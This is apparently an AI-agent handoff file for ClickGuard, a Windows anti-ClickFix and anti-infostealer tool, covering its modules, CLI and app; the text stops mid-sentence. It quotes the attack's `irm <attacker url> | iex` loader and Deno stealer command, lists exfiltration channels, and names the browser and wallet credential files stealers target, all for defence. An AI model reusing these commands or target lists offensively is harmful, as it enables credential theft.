# Handoff

Last updated: **2026-12-16**. This is the complete project memory: a new session should need nothing
else. Read this first, then [README](../README.md).

Personal and incident details (the owner's PC, the infection timeline, account clean-up, env files,
other projects) live in **`docs/HANDOFF.local.md`**. That file is git-ignored and never pushed. Read
it too when it exists.

---

## 1. What this project is

**ClickGuard** is a Windows protection layer that runs **alongside Microsoft Defender** and covers
gaps Defender leaves open. It was built after a real **ClickFix** attack:
1. A fake Cloudflare CAPTCHA page told the user to press Win+R and paste
   `irm '<attacker url>' | iex`.
2. Stage 2 installed **Deno via winget**.
3. It then ran `deno run --allow-net --allow-ffi %TEMP%\deno-my-<sid>.ts`, an infostealer that uses
   a signed runtime, so antivirus trusts it.

The owner asked for:
1. Protection against installing this kind of malware.
2. Clean-up of an existing infection.
3. Clean-up through Microsoft Defender.
4. A desktop app (Tauri).
5. A "best system protector" that closes the gaps Windows Security leaves open.
6. Tracking of suspicious or anonymous data being sent out of the PC.

It ships as:
- **`clickguard.exe`**: a Rust library + CLI (`src/`)
- **`clickguard-app.exe`**: a Tauri 2 desktop app with a tray icon (`app/`), using the same library

| Repo | Local path | Remote / branch |
|---|---|---|
| clickguard | `D:\Project\clickguard` | `https://github.com/ItsRohith-A/clickguard.git`, `main` |

## 2. Owner decisions and rules (follow these)

| Rule | Detail |
|---|---|
| **Commits** | Commit or push **only when the owner asks in that turn**. Pushing needs its own explicit OK, even if a commit was approved. **Never add `Co-Authored-By` or any AI trailer** (global rule in `~/.claude/CLAUDE.md` and memory). Commit messages end with the last line of real content. Use a message file for multi-line messages (PowerShell here-strings broke `git commit -F -`). |
| **Antigravity** | The owner uses the Antigravity IDE as a second agent. The usual flow: Claude writes a prompt file in `docs/` → owner gives it to Antigravity → Claude reviews the diff, fixes small things, commits on request. Never revert Antigravity's work without asking. |
| **Frontend** | **React 19 + Vite 8 + TypeScript + Tailwind v4 + lucide-react + zustand + Manrope/JetBrains Mono** (the Overlay project's stack, `D:\New folder (2)\overlay\apps\desktop`), migrated 2026-12-16 at the owner's request. Source `app/ui/src`, built to `app/dist` (git-ignored), which Tauri embeds. Dark-first "security console" look: glass panels, cyan→violet brand, severity red/orange/amber/slate. |
| **Untrusted text** | Process names, paths, domains, commands, evidence and event details may come from malware. Always `esc()` or `textContent`; never put raw text into `innerHTML`. |
| **Privacy** | No telemetry. Only public threat lists are downloaded. Don't put the owner's name, email or PC details in requests to outside services or in pushed files. |
| **Test strings** | Never put a real malicious URL together with `irm\|iex` on a command line, in tests or in files: Defender quarantines them (`Trojan:Win32/SuspIex.C!MTB`). Tests use `evil-captcha.example` / `test.invalid`. `clickguard check` reads stdin (`"<text>" \| clickguard check`). If Defender alerts on such a string, choose **Remove**, never Allow. |
| **Security severity** | In a security app, red means danger. Severity must never be colour-only. |
| **Communication** | The owner writes short messages with typos and uses screenshots. The session used a "caveman" terse-reply plugin. Be brief and concrete. |

## 3. Repository state (2026-12-16)

- `main` = **`91eea57`**, 1 commit **ahead of origin** (not pushed: the owner was asked several
  times and hasn't answered). Everything up to `479ec84` is on GitHub.
- **Uncommitted work (2026-12-16), all built and tested; commit and push only when asked:**

  | Change | Files |
  |---|---|
  | Handoff files, plus a `.gitignore` entry for `docs/HANDOFF.local.md` | `docs/HANDOFF.md`, `.gitignore` |
  | **Stop a running Defender scan:** `defender::cancel_scan()` runs `MpCmdRun.exe -Scan -Cancel`. Defender returns `0x80070005` (needs admin) when the scan was started elevated, and that is turned into a clear message. There is a `defender_cancel` Tauri command, an always-visible "Stop running scan" button on the Scan page, and `api.defenderCancel`. | `src/defender.rs`, `app/src-tauri/src/main.rs`, `app/ui/index.html`, `app/ui/js/api.js`, `app/ui/js/scan.js` |
  | **No false error after Stop.** A cancelled `Start-MpScan` fails with "Errors were encountered when attempted to scan your device". The `defenderStopRequested` flag turns that into "Defender scan stopped". | `app/ui/js/scan.js` |
  | **The elevated relaunch no longer dies with its console.** `relaunch_admin` passes `--elevated`; in debug builds `main()` then calls `FreeConsole()` (windows-sys `Win32_System_Console` added to the app crate). | `app/src-tauri/src/main.rs`, `app/src-tauri/Cargo.toml`, `Cargo.lock` |
  | **No popping PowerShell windows.** Without a console, every child console process opened its own window (dozens of `powershell.exe` windows). `scan::quiet(program)` creates a `Command` with `CREATE_NO_WINDOW` (0x08000000) and is now used for powershell, curl (intel), logman (ETW), MpCmdRun and the relaunch. **Every new `Command` for a console program must use `scan::quiet`.** | `src/scan.rs`, `src/intel.rs`, `src/net.rs`, `src/defender.rs`, `app/src-tauri/src/main.rs` |
  | **False positive:** `%TEMP%\__PSScriptPolicyTest_*.ps1` files are written by PowerShell itself on every start. `temp_scripts` now skips them. | `src/scan.rs` |

  Suggested commit: "Stop Defender scans, hide helper consoles, fix elevated relaunch and
  PSScriptPolicyTest false positive". No trailer.
- **Second batch (2026-12-16, uncommitted, built and tested):**
  - Security fixes from the review: clipboard guard no longer skips text over 32 KB (`clipboard::analysis_text`, up to 8 MiB); allowlist can't be fooled by `https://trusted@evil/` or a second scheme-less download (`rules::remote_hosts`); tripwire trusts readers by exact name + valid vendor signature + folder, not name prefix (`tripwire::owner_ok`), dedupes events by RecordId and reads them via `Properties` (cheaper than ToXml); a non-ClickGuard program squatting on port 47913 no longer stops the guard (`guard::lock_holder`); process guard also checks programs started from user-writable folders (renamed-powershell bypass); `kill_tree` skips PID-reused "children"; `__PSScriptPolicyTest_` skip only for files ≤ 64 bytes; `cancel_scan` error shows the last non-empty line.
  - New `src/util.rs` (`quiet`, `powershell`, cached parallel `signatures`, folder helpers). `scan::quiet`/`scan::powershell` re-export it.
  - **New running-process scanner** `src/procscan.rs`: rules on command lines, Windows-name masquerading / look-alike names, unsigned programs in user folders, deleted program files, script hosts running user-folder scripts, Office-spawned shells, network verdicts. CLI `clickguard ps [--all] [--json]`; Tauri `process_scan`, `process_kill`, `process_quarantine`, `reveal_path`; `clean::quarantine_now`. `scan::collect` uses it (only rule hits and masquerades keep High/Critical there, so `clean` never pre-selects killing an app just for being unsigned). About 7 s first run (signatures of user-folder programs only, cached).
  - Whole UI rebuilt in React (see Frontend rule and section 7).
- **Third batch (2026-12-16, uncommitted, built and tested):**
  - **Incidents** (`src/incidents.rs`, modelled on the Sentra SOC dashboard): High/Critical alerts
    from `events.jsonl` (last 14 days) are grouped per program (path, else name; settings
    tampering per day) with a 60-minute gap rule, and a ClickFix paste is joined to the shell that
    ran within 5 minutes. Each incident gets a title, MITRE ATT&CK IDs, an attack path
    (nodes/edges), affected assets with risk, a triage timeline, a recommended response and a
    confidence score. Status (open/contained/resolved) is saved in `incidents.json`; a blocked
    paste or killed-and-gone program starts as contained. `contain(id)` stops the program (only if
    the PID still runs the same file), firewall-blocks it, quarantines it if it lives in a user
    folder, and blocks its High+ remote IPs. Lower alerts count as "noise".
    CLI `clickguard incidents`; Tauri `incidents_list`, `incident_contain({id})`,
    `incident_set_status({id,status})`.
  - **`store::log_event_meta` + `EventMeta`**: every detector now writes structured facts (kind,
    pid, process, path, parent, remote ip/domain/port, target, rules, action) under `meta` in
    `events.jsonl`, so incidents never parse text. Old lines are back-filled from their summaries.
  - conhost.exe is no longer flagged as a "child of a malicious process" (Windows attaches it to
    every console program).
  - UI: new Incidents page (default page), collapsible sidebar (expanded with labels or icon rail
    with tooltips; button or Ctrl+B; remembered in `clickguard.sidebar`), slide-in Theme panel
    (sidebar "Theme" button / Ctrl+K), breadcrumb top bar with
    watching-processes pill, live clock and alerts bell, Sentra palette.
  - **Theme system** (see section 7, "Themes").
- **Fourth batch (2026-12-16, uncommitted, built and tested): Secret Vault (Phases 1–4 + Part A review fixes)**
  - **Discovery (`src/secrets/patterns.rs`, `discover.rs`):** scans configurable dev/doc roots + fixed-drive project folders + well-known user credential stores, skipping build/vendor dirs anywhere and Windows/Program Files only at drive roots (so project `windows\` folders are scanned). Reads UTF-8 (BOM) and UTF-16 LE/BE files into `Zeroizing<String>`. Batched `git ls-files`/`check-ignore` and bounded (max 8 concurrent) Win32 SID-based DACL checks within a 20 s total budget. Caches `last_scan` for 24 h for `scan.rs` (`area: "secrets"`, never auto-fixed by `clean`). Enforces scan-set validation and Windows/Program Files exclusions on `restrict_file`, `unrestrict_file`, `ignore_path`.
  - **Encrypted vault & `clickguard run` (`src/secrets/dotenv.rs`, `vault.rs`, `import.rs`, `run.rs`):** lossless dotenv parser/serializer (byte-identical on unedited lines), XChaCha20-Poly1305 per-project vaults (`%LOCALAPPDATA%\clickguard\vault\<id>.cgv`) wrapped with DPAPI (Standard) or DPAPI + Argon2id 64 MiB (Strict), atomic writes (`MoveFileExW`), `.env` stubbing + `.gitignore` updates + `.clickguard.json`, `clickguard run [--project] [--only] [--mount] -- <cmd>` with Ctrl+C forwarding and stale-mount cleanup, and app-side unlock cache with 30 s idle auto-lock ticker.
  - **Watch & Incidents (`src/secrets/watch.rs`, `tripwire.rs`, `incidents.rs`):** decoy honeytoken files (`Documents\dev-backup\.env`, `source\old-api\.env.production`), read-tripwire targets (`TargetKind::Browser|Secret|Decoy`, Critical/High files capped at 200), reader policy ignoring verified-signed dev tools and system readers, flagging unsigned/user-folder/script-host/High+ network readers as High and 60 s multi-project sweeps or decoy reads as Critical, `secret-read` incidents with MITRE `T1552.001`/`T1552.004`/`T1555`, and a persistent per-key **Rotation checklist** in `incidents.json`.
  - **Hardening extras (`src/secrets/broker.rs`, `vault.rs`, `clipboard.rs`, `discover.rs`):** user-DACL named-pipe approval broker (`\\.\pipe\clickguard-vault-<SID>`, `PIPE_REJECT_REMOTE_CLIENTS`) with Allow once / Always / Deny modal, Windows Hello unlock (`KeyCredentialManager` signature-derived key) with passphrase fallback, lock on Windows session lock / logoff / sleep (`WTSRegisterSessionNotification` + `WM_POWERBROADCAST`), `clickguard secrets hook install|remove|status` + `--staged` pre-commit scanning, and Windows clipboard hygiene (`ExcludeClipboardContentFromMonitorProcessing`, `CanIncludeInClipboardHistory=0`, `CanUploadClipboardContent=0`, skipped by `clipboard.rs`).
  - **Review fixes (Claude, same day):** broker serves only ClickGuard's own binaries (same folder, `bin\`, or parent of `bin\`; others get `Fallback`, which reveals nothing) and the CLI checks the pipe server the same way (`GetNamedPipeServerProcessId`); pipe created with `FILE_FLAG_FIRST_PIPE_INSTANCE` (squatting logged as tamper); broker requests carry the command file name only, never arguments. Windows Hello no longer stores a plain-DPAPI copy of the Strict key: the key is wrapped with Argon2id(Windows Hello `KeyCredentialManager` RSA signature of a per-vault challenge), format `hello2:`; old wraps are dropped on load. Kill + firewall on Critical secret reads only for unsigned / user-folder programs, never trusted dev tools, ClickGuard itself or signed sync/backup clients (OneDrive, Dropbox, Google Drive, iCloud, Backblaze, Veeam, Macrium); a sweep by a trusted dev tool is High, not Critical. Decoys are excluded from discovery, never overwrite or delete a non-decoy file. Session watcher uses a registered window class + hidden top-level window (sent `WM_WTSSESSION_CHANGE` and broadcast `WM_POWERBROADCAST` both reach its window procedure; tested). Unit tests use a temp data dir (`store::data_dir` under `cfg(test)`).
  - **`clickguard install-cli [--remove]`:** copies the CLI to `%LOCALAPPDATA%\clickguard\bin`, adds that folder to the user PATH (registry type kept, `WM_SETTINGCHANGE` broadcast) and hard-links `clickguard.exe` into `%LOCALAPPDATA%\Microsoft\WindowsApps` (on PATH by default), so the command works in terminals and editors that are already open. `harden --autostart` runs it too; the app refreshes the link at startup once the CLI is installed. The broker accepts the WindowsApps path only when it is the same file (volume + file index) as the installed CLI.
  - **Known limits:** remembered "Always" approvals live in `secrets.json`; same-user malware can edit them (and can DPAPI-decrypt Standard vaults anyway). Strict is the real boundary. Windows Hello signing prompt not yet verified on hardware.
  - **UI:** **Secrets** page (`app/ui/src/pages/Secrets.tsx`) with Vault project cards, Project drawer (masked keys, 20 s Reveal, 30 s clearing Copy, add/edit/delete, Windows Hello, run snippet, access log, Restore), Watch panel (decoys switch, watched count, last read, admin banner, broker approvals), "Protect with Vault" modal, findings table, scan roots drawer, top-bar `"Vault unlocked · mm:ss"` pill, Protection `"Secret files"` layer, and Incidents rotation checklist.
- `cargo test -p clickguard`: 47 passed, 1 ignored (`net::debug_live_sockets`, a manual live-socket
  dump).
- `cargo build -p clickguard-app` builds cleanly.

| Commit | What |
|---|---|
| `b8d4518` | Initial commit (GitHub) |
| `04565ea` | CLI + Tauri app: clipboard/process guards, scan, clean, Defender, harden |
| `7b3d0ac` | Network monitor, credential tripwire, tamper watch, clipper detection, firewall, intel |
| `bdbe35d` | Threat intel moved off the retired URLhaus feed (Feodo + IPsum + HaGeZi) |
| `6f866a5` | `custom-protocol` tauri feature so the elevated relaunch works in dev |
| `d0207af` | False positives fixed: exclusion baseline, Windows-Update services, signed AppData apps |
| `479ec84` | UI redesign (Antigravity) + two review rounds of fixes + UI prompts in `docs/` |
| `91eea57` | Clean shows its report immediately; the Defender quick scan runs after with progress |

## 4. Layout

```
Cargo.toml              workspace members ".", "app/src-tauri"; release: lto, strip
package.json            pnpm; devDependency @tauri-apps/cli ^2 (2.13.1); scripts tauri/dev/build
.gitignore              /target, /app/src-tauri/target, /app/src-tauri/gen, *.quarantined,
                        /node_modules, docs/HANDOFF.local.md
src/main.rs             CLI (clap derive)
src/lib.rs              pub mods: clean clipboard defender firewall guard harden intel net procscan
                        procwatch rules scan secrets store tamper tripwire util
app/src-tauri/          Tauri shell (src/main.rs = commands + tray), tauri.conf.json, icons/,
                        capabilities/default.json (core:default), build.rs
vite.config.ts          root app/ui, outDir app/dist, React compiler, Tailwind v4
app/ui/                 index.html, tsconfig.json, src/main.tsx App.tsx index.css (tokens),
                        src/lib/ ipc.ts types.ts store.ts (zustand) format.ts theme.ts mock.ts (dev-only),
                        src/components/ ui.tsx (kit) Shell.tsx (sidebar, top bar, toasts, confirm, Ctrl+K),
                        src/pages/ Overview Processes Network Secrets Scan Protection Activity Tools
docs/                   HANDOFF.md, USER-GUIDE.md, ARCHITECTURE.md, SECURITY.md, DEVELOPMENT.md,
                        ROADMAP.md (missing features to build), Antigravity prompts (*-PROMPT*.md)
CHANGELOG.md            per-commit changes; "Unreleased" lists uncommitted work
```

**Crates:** anyhow, arboard 3, argon2 0.5, base64 0.22, chacha20poly1305 0.10, chrono, clap 4,
netstat2 0.11, ferrisetw 1.2, notify-rust 4, rand_core 0.6, regex, rpassword 7, serde, serde_json,
sysinfo 0.40 (`System::new()` returns a `Result`), winreg 0.56, windows 0.57 (`Security_Credentials_UI`),
windows-sys 0.59 (Foundation, Security, Authorization, Cryptography, Storage_FileSystem, Console,
DataExchange, IO, Memory, Pipes, RemoteDesktop, Threading, UI_WindowsAndMessaging), zeroize 1.
App: tauri 2 (`tray-icon`, `custom-protocol`), tauri-build 2.

**Data folder** `%LOCALAPPDATA%\clickguard\`:
- `events.jsonl`: event log
- `allowlist.txt`
- `baseline.json`: tamper baseline
- `app-settings.json`: guard Config saved by the app
- `secrets.json`: secret scan roots, ignored paths, ACL backup index, 24 h scan cache, mounts, auto-lock setting
- `secrets-acl/`: saved `icacls` backups before restricting files
- `vault/`: user-only DACL folder holding `<project_id>.cgv` encrypted project vaults
- `tripwire.json`: armed marker
- `last_blocked.txt`
- `intel/`: feed caches
- `quarantine/`
- `backup/`: per-clean backups
- `bin/`: CLI copy installed by harden

## 5. Engine (src/)

### appnet.rs: per-app internet control (2026-12-18, uncommitted)
- `list()` → `AppList { apps, admin }`: Start Menu shortcuts (PowerShell WScript.Shell, cached
  2 min), Uninstall registry `DisplayIcon` exes, `WINDOWS_TOOLS` (download LOLBins), live TCP
  owners and programs with ClickGuard rules. Installers/uninstallers/redists are skipped; an entry
  inside another app's folder is merged into it. ~4 s.
- An app "owns" its folder unless the folder is shared (Program Files root, Windows, profile,
  AppData roots, Desktop, Downloads, …) or holds another listed app; then only the exe is blocked.
- `set_blocked(path, bool)`: Outbound + Inbound rules per file, Description `ClickGuard app:<id>`,
  DisplayName `ClickGuard block: <app> (<exe>, out|in)`. Then `SetTcpEntry` cuts IPv4
  connections (needs windows-sys `Win32_NetworkManagement_IpHelper`). Allow removes rules by
  description or program path. `protected_reason()` refuses core Windows, Defender, ClickGuard.
- Tauri `apps_list`, `apps_files({path})`, `apps_set_blocked({path,blocked})`; UI page
  `pages/Apps.tsx` ("App Internet" in the sidebar). Not verified as admin yet.

### rules.rs: pasted-command detection
- `Severity` is Low < Medium < High < Critical and serializes as `"Low"|"Medium"|"High"|"Critical"`.
- `Hit { rule, severity, why }`; `Allowlist` holds trusted installer domains (for example `get.scoop.sh`).
- Rules:
  - `download-and-execute` (download + execute + remote)
  - `fake-verification-comment` ("I am not a robot", "Verification ID", …)
  - `mshta-remote`
  - `deno-loader-install`
  - `deno-ffi-script`
  - `hidden-powershell-network`
  - `lolbin-download` (certutil, bitsadmin, …)
  - `rundll-regsvr-remote`
  - `msiexec-remote`
  - `interpreter-with-url`
  - `encoded-payload` (decodes `-EncodedCommand`)
- `normalize()` strips carets, quotes and backticks before matching.

### clipboard.rs
- Polls `GetClipboardSequenceNumber` every 100 ms.
- **ClickFix block:** replaces the clipboard with a `# WARNING …` line and stores the original in
  `last_blocked.txt` (release with `clickguard release` or Tools → put back).
- **Clipper:** for BTC, ETH, Tron, XMR, LTC and DOGE:
  - A different address of the same kind within 1.5 s puts the original back (Critical).
  - A clipboard owner PID that isn't the foreground app, and not a known clipboard tool, is High.

### procwatch.rs
- Watches shells (powershell, pwsh, cmd, mshta, wscript, cscript, deno, …).
- Flags:
  - shell-from-Run-dialog (parent explorer.exe plus a URL)
  - child-of-malicious-process
- With `kill` on, kills the whole process tree, but not on the first pass (existing processes are
  only reported).
- Also provides `find_running`, `process_info`, `kill_pid_tree`, `cmdline`, `snapshot`.

### guard.rs: runtime
- Atomic flags: CLIPBOARD, PROCESS, KILL, NETWORK, AUTOBLOCK, TRIPWIRE, PERSISTENCE.
- `Config { clipboard, process, kill, network, autoblock, tripwire }` defaults to all true except
  autoblock false (`#[serde(default)]`). `GuardState { running, ..config }` is flattened.
- `start(cfg)` takes the single-instance lock on **TCP 127.0.0.1:47913** (with a short retry, so an
  elevated relaunch can take over). It then spawns clipboard, procwatch, net and tripwire,
  **tamper_watch (every 2 min, always on while running, no switch)** and persistence_watch
  (every 15 min).
- `set(cfg)`, `state()`.

### net.rs: outbound monitor
- Polls the TCP table every 1.5 s (netstat2) and keeps `RECENT` (max 2000).
- `Conn { time, pid, process, path, remote_ip, remote_port, domain, severity, reasons, signed, action }`.
- `stats()` returns `NetStats { total, suspicious, critical, processes }`.
- **Domains:**
  - The ETW Microsoft-Windows-DNS-Client provider `{1c95126e-7eea-49a9-a3fe-a378b03ddb4d}`, event
    3008, session `ClickGuard-DNS`, needs **admin** (`ETW_ACTIVE`).
  - Otherwise it falls back to `Get-DnsClientCache`. That is empty on this PC because of DoH.
- **Signatures:** `Get-AuthenticodeSignature`, cached.
- **`classify()` flags:**
  - CHANNELS: Telegram bot API, Discord webhooks, paste sites, file drops, ngrok, trycloudflare,
    dynamic DNS, webhook.site, public-IP lookups
  - Tor ports and RAT ports
  - script hosts online (High when connecting to a bare IP)
  - **unsigned** programs from Temp/Downloads/AppData (High)
  - intel IP and domain hits
- Validly signed AppData apps are **not** flagged. deno.exe is caught as a script host.
- `respond()` logs and notifies High and above. With autoblock on, Critical connections that weren't
  seen on the first pass are firewall-blocked and killed.
- Tests: `stealer_to_telegram_is_critical`, `legit_apps_are_quiet`,
  `unsigned_downloads_program_online_is_high`, `local_ranges`.

### intel.rs
- Feeds, downloaded with curl.exe and refreshed every 24 h:

  | Feed | Severity |
  |---|---|
  | abuse.ch **Feodo** `ipblocklist.txt` | Critical |
  | **IPsum level 3** (stamparm; IPs on 3+ blocklists) | High |
  | **HaGeZi TIF medium onlydomains** | Critical |

  Around 17k IPs and 289k domains in total.
- Each source updates independently and reports its own error. `ip_hit(ip)` returns
  `(source name, severity)`; `is_bad_domain` also matches parent domains.
- abuse.ch **URLhaus/ThreatFox exports return 410** without an Auth-Key since 21 Oct 2026 (free key
  at auth.abuse.ch). They are not used.

### firewall.rs
- PowerShell `New-NetFirewallRule` in group **"ClickGuard"**.
- `block_program`, `block_ip`, `list` (`Rule {n, i}`), `remove(id)`.
- Access denied becomes the message "needs Administrator".

### tripwire.rs: credential theft (admin)
- **Targets:** Chromium-family Local State, Login Data, Cookies, Web Data and MetaMask per profile;
  Opera; Firefox logins.json, key4.db, cookies.sqlite; Discord leveldb; Telegram tdata; Exodus,
  Electrum and Atomic wallets.
- `enable()` adds a SACL `FileSystemAuditRule('Everyone','ReadData')` and runs `auditpol` File System
  `{0CCE921D-69AE-11D9-BED3-505054503030}`. `disable()` reverses it.
- `run()` polls Security **event 4663** every 5 s. A reader that isn't the owning app is Critical;
  with kill on, it is killed and firewall-blocked. There is a SYSTEM_READERS allowlist.
- Two halves, and both must be on for real protection: **armed** (`tripwire_set`) and the
  **guard flag** (`Config.tripwire`). The UI keeps them in sync.

### tamper.rs
- `Baseline { proxy, root_certs, services, defender_exclusions: Option<Vec> }` in `baseline.json`.
  It is created on the first check; `clickguard baseline` / `accept_baseline` re-accepts.
- **Checks:**
  - proxy/PAC changes
  - hosts file (grouped per target IP, BOM-safe):
    - security sites sinkholed: High
    - login/payment sites redirected: Critical
    - other external redirects: Medium
  - new root certificates (High in the CurrentUser store)
  - unknown public DNS servers (`0.0.0.0` counts as private)
  - Defender exclusions:
    - new since the baseline: High
    - existing: Medium, "make sure you added it on purpose"
  - new services:
    - ones running scripts or user-folder binaries: High
    - svchost/System32/drivers services: skipped (Windows Update adds them)
- A baseline taken **without admin** can't see exclusions. The first admin run adopts the current
  exclusions instead of calling them NEW. Older baselines stored `[]` for "not seen".

### scan.rs / clean.rs
- **Scan checks:**
  - Defender status and threats
  - running processes
  - autoruns (Run keys)
  - RunMRU (Win+R history)
  - scheduled tasks
  - startup folders
  - PowerShell history
  - PowerShell event log 4104
  - Deno leftovers
  - temp scripts
  - tamper checks
  - live network
- `Finding { severity, area, location, reason, evidence, fix: Option<Fix> }`.
- **Fix types:**
  - `DeleteRegValue`, `DeleteRunMru`, `DeleteTask`
  - `Quarantine`
  - `RemoveUserPathEntry`, `DeleteDir`, `RemoveHistoryLine`
  - `KillTree`
  - `DefenderRemoveThreats`, `DefenderEnableRealtime`
  - `ResetProxy`
  - `CommentHostsLines { lines }`
  - `RemoveDefenderExclusion { kind, value }`
  - `BlockProgram { path }`
- `clean::execute()`:
  1. Creates a backup dir.
  2. Kills processes first.
  3. Applies the fixes.
  4. Optionally runs a Defender quick scan.

  It returns a `CleanReport` and records `malware_ran` (evidence the payload executed).
- `recommended()` pre-selects findings.

### defender.rs, harden.rs, store.rs
- **defender.rs:** `status()` (Av/Rtp/Age), `active_threats()`, `remove_threats`, `enable_realtime`,
  `update_signatures`, `scan(kind)` (`Start-MpScan`; blocks until done; a cancelled scan returns an
  error), `cancel_scan()` (`MpCmdRun -Scan -Cancel`, needs admin when the scan was started
  elevated), `offline_scan()` (**reboots now**).
- **harden.rs:**
  - **NoRun** policy `HKCU\Software\Microsoft\Windows\CurrentVersion\Policies\Explorer\NoRun=1`.
    This blocks Win+R, which then shows Windows' "Restrictions… contact your system administrator"
    dialog. That is *intended*.
  - PowerShell script block logging (HKLM, needs admin).
  - Autostart of the app with `--hidden`.
  - Opens keys with `KEY_SET_VALUE` only. Asking for full access caused "Access is denied (os error 5)".
  - Steps run independently and report ok/skip/fail.
- **store.rs:** `log_event`, threaded `notify`, allowlist, quarantine, `last_blocked`, `release`.

### secrets/ (`patterns.rs`, `discover.rs`, `dotenv.rs`, `vault.rs`, `import.rs`, `run.rs`, `watch.rs`, `broker.rs`)
- **patterns.rs:** regex + Shannon entropy (≥ 3.5, len ≥ 16) secret detection, placeholder filtering, passphrase-protected key exclusion, masking (≤ 4+4 chars and ≤ 25% of length), and `SensitiveText` (`Zeroizing<String>`, `Debug` = `"***"`).
- **discover.rs:** configurable root walk (depth 8, ≤ 1 MiB, 20 s total budget covering walk + git + ACL), UTF-8/UTF-16 decoding, Win32 SID-based DACL inspection (`S-1-5-18`, `S-1-5-32-544`, `S-1-3-0`, current user SID), bounded ≤ 8 ACL workers, scan-set validation for `restrict_file`/`unrestrict_file`/`ignore_path`, 24 h scan cache for `scan.rs`, and `secrets hook` / `--staged` git pre-commit scanning.
- **dotenv.rs & vault.rs:** lossless dotenv layout preservation, XChaCha20-Poly1305 AEAD (`clickguard-vault-v1:<project_id>` AAD) wrapped with DPAPI (Standard) or DPAPI + Argon2id (`m=64 MiB, t=3, p=1`, Strict), optional Windows Hello unlock (key derived from a `KeyCredentialManager` signature, not DPAPI), atomic `MoveFileExW` writes, idle auto-lock + session lock/sleep watcher (`WTSRegisterSessionNotification` + `WM_POWERBROADCAST`), and clipboard-hygiene copy (`ExcludeClipboardContentFromMonitorProcessing`, `CanIncludeInClipboardHistory=0`, `CanUploadClipboardContent=0`, 30 s auto-clear, ignored by `clipboard.rs`).
- **import.rs & run.rs:** `.env` zero-overwrite + stubbing, idempotent `.gitignore` updates, `.clickguard.json` project marker, byte-identical restore, `clickguard run` env injection (broker-first with Phase 2 fallback, `.cmd`/`.bat` resolution, Ctrl+C forwarding) and user-only `--mount` files with dead-PID cleanup on run & guard start.
- **watch.rs & broker.rs:** decoy honeytoken files, `tripwire.rs` `TargetKind::Secret|Decoy` read auditing, trusted-dev-tool & system-reader policy, 60 s multi-project stealer sweep detection, and user-DACL named-pipe approval broker (`\\.\pipe\clickguard-vault-<SID>`, `PIPE_REJECT_REMOTE_CLIENTS`).

## 6. CLI

```
clickguard watch [--no-kill] [--no-clipboard] [--no-process] [--no-network] [--autoblock] [--no-tripwire]
clickguard net [--seconds N] [--all]
clickguard tripwire on|off|status
clickguard firewall list | block-program <path> | block-ip <ip> | remove <id>
clickguard intel                 # refresh feeds, per-source result
clickguard baseline              # accept current tamper state
clickguard scan [--json]
clickguard clean [--yes] [--include-medium] [--remove-deno] [--no-defender-scan]
clickguard defender [--full] [--offline]
"<text>" | clickguard check      # or: clickguard check -  (stdin)
clickguard release               # put last blocked clipboard text back (asks YES)
clickguard allow <domain>
clickguard harden [flags]        # no flags = all; skips admin-only steps when not elevated
clickguard unharden [--logging]  # restores Win+R; PowerShell logging is kept unless --logging
clickguard secrets scan [--json] [--root <dir>] [--staged]
clickguard secrets hook install|remove|status
clickguard secrets import <path> [--strict] [--prefer vault|file]
clickguard secrets restore [<project>] [--delete-vault]
clickguard secrets list [--project <id>]
clickguard secrets get|set|rm <project> <key>   # set reads from stdin (--stdin) or hidden prompt
clickguard secrets lock
clickguard install-cli [--remove]   # `clickguard` in every terminal, no restart
clickguard run [--project <id>] [--only K1,K2] [--mount <file>] -- <cmd> [args...]
```

## 7. Desktop app

- **tauri.conf.json:**
  - `frontendDist: "../dist"`, `beforeDevCommand`/`beforeBuildCommand`: `pnpm web:build`, `withGlobalTauri: true`, identifier `com.clickguard.app`, v0.1.0
  - window `main` 1280×820 (min 1040×680), `visible:false` (Rust shows it), centered
  - CSP `default-src 'self'; style-src 'self' 'unsafe-inline'; script-src 'self'; img-src 'self' data:; connect-src ipc: http://ipc.localhost`
    (no inline scripts, which is why `theme-init.js` exists)
  - NSIS installer `installMode: currentUser`
- **Rust shell (`app/src-tauri/src/main.rs`):**
  - The tray menu has Open, Scan and Quit; the close button hides to the tray; `--hidden` starts in
    the tray. `--elevated` is set by `relaunch_admin`; in debug builds it makes the app
    `FreeConsole()` so closing the new console can't kill it.
  - The guard Config is persisted in `app-settings.json`.
  - `relaunch_admin` uses UAC.
- **Commands** (the full payload contract is in `docs/UI-REVAMP-PROMPT.md` → "Backend API"):
  - Status and guard: `get_status`, `set_guard({config})`, `relaunch_admin`, `open_data_dir`
  - Network: `net_connections({min,limit})`, `firewall_list`, `firewall_block({program,ip})`,
    `firewall_remove({id})`, `intel_update`
  - Tripwire and baseline: `tripwire_status`, `tripwire_set({on})`, `accept_baseline`
  - Defender: `defender_status`, `defender_scan({kind})`, `defender_cancel`, `defender_offline`
  - Scan and clean: `run_scan`, `run_clean({indices, defenderScan})`
  - Hardening: `apply_harden` / `revert_harden({runDialog, logging, autostart})`
  - Incidents: `incidents_list`, `incident_contain({id})`, `incident_set_status({id,status})`,
    `incident_set_rotated({id,key,rotated})` (status `"open"|"contained"|"resolved"`)
  - Processes: `process_scan`, `process_kill({pid})`, `process_quarantine({pid,path})`, `reveal_path({path})`
  - Secrets & Vault: `secrets_scan`, `secrets_roots_get`, `secrets_roots_set({roots})`,
    `secrets_restrict({path})`, `secrets_unrestrict({path})`, `secrets_ignore({path})`,
    `secrets_projects`, `secrets_keys({project})`, `secrets_reveal({project,key})`,
    `secrets_copy({project,key})`, `secrets_set({project,key,value})`, `secrets_delete({project,key})`,
    `secrets_import({path,strict,passphrase,resolutions})`, `secrets_restore({project,deleteVault,passphrase})`,
    `secrets_unlock({project,passphrase})`, `secrets_lock`, `secrets_settings_get`,
    `secrets_settings_set({autoLockMinutes})`, `secrets_watch_status`, `secrets_decoys_set({on})`,
    `secrets_approvals`, `secrets_approve({id,decision})`, `secrets_approved_list`,
    `secrets_approved_clear({project})`, `secrets_hello_available`, `secrets_hello_enable({project})`,
    `secrets_unlock_hello({project})`
  - Tools and activity: `check_text`, `recent_events({limit})`, `allowlist_get`, `allowlist_add`,
    `allowlist_remove`, `release_blocked`

  **JS passes args in camelCase** (Tauri converts them to snake_case).
  `net_connections.min` accepts `"low"|"medium"|"high"` (lowercase) or null.
- **UI (`app/ui/src`, React):** pages **Incidents** (default: alert queue with open/contained/resolved
  tabs, lifecycle stepper, KPIs with a time-to-contain timer, attack-path graph, affected-asset
  cards with Contain/Investigate, threat-level orb, automated-triage timeline with a
  "Needs approval" Contain card, "All quiet" empty state), Overview (protection score ring, live sparklines, layer bento),
